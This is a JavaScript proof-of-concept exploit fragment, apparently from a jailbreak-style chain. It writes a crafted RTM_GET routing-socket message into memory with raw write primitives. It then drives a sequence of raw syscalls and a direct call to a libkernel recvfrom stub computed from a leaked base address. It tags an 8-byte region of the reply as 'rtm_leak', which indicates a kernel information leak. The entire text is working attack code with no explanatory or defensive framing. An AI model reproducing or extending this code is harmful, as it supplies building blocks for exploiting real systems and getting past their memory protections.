// RTM_GET retry: sleep after write, then full-stub recvfrom + errno.
function poc_run() {
  const base = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const msg = malloc(0x400);
  const reply = malloc(0x1000);
  const opt = malloc(16);
  const ts = malloc(0x10);
  write32(opt, 5);
  write64(ts, 0);
  write64(ts + 8, 10000000); // 10 ms

  const MSG_LEN = 0x1f0;
  write16(msg + 0, MSG_LEN);
  write8(msg + 2, 5);
  write8(msg + 3, 4);
  write32(msg + 12, 0x41);
  write32(msg + 20, 0x1234);
  write8(msg + 0x98, 0x58);
  write8(msg + 0x99, 2);
  write32(msg + 0x9c, 0x0100007f);
  write8(msg + 0xf0, 0xff);
  write8(msg + 0xf1, 28);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'rtm_head', addr: reply, length: 32 },
    { tag: 'rtm_leak', addr: reply + 0x198, length: 8 },
  ];

  return [
    { rax: SYSCALL.socket, address: native_context.targets.syscall_wrapper, args: [17, 3, 0], tag: 'rtm_socket' },
    { rax: SYSCALL.setsockopt, address: native_context.targets.syscall_wrapper, args: [5, 0xffff, 0x20, opt, 16], tag: 'rtm_sockopt' },
    { rax: SYSCALL.write, address: native_context.targets.syscall_wrapper, args: [5, msg, MSG_LEN], tag: 'rtm_write' },
    { rax: SYSCALL.nanosleep, address: native_context.targets.syscall_wrapper, args: [ts, 0], tag: 'rtm_sleep' },
    { address: base + 0x1cd70, args: [5, reply, 0x1000, 0x80, 0, 0], tag: 'rtm_recv_full' },
    { address: native_context.targets.errno_fn, args: [], tag: 'errno' },
    { rax: SYSCALL.close, address: native_context.targets.syscall_wrapper, args: [5], tag: 'rtm_close' },
  ];
}
